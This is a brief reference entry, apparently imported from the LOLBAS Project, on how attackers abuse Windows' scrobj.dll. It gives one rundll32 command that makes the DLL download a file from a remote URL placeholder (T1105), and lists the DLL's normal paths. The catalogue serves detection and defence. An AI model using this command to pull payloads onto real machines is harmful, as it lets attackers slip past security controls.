---
title: "Scrobj.dll (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Scrobj.dll

Windows Script Component Runtime

## How attackers use it
- **Download** (T1105): Once executed, scrobj.dll attempts to load a file from the URL and saves it to INetCache.
  `rundll32.exe C:\Windows\System32\scrobj.dll,GenerateTypeLib {REMOTEURL:.exe}`

## Normal locations
- `c:\windows\system32\scrobj.dll`
- `c:\windows\syswow64\scrobj.dll`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
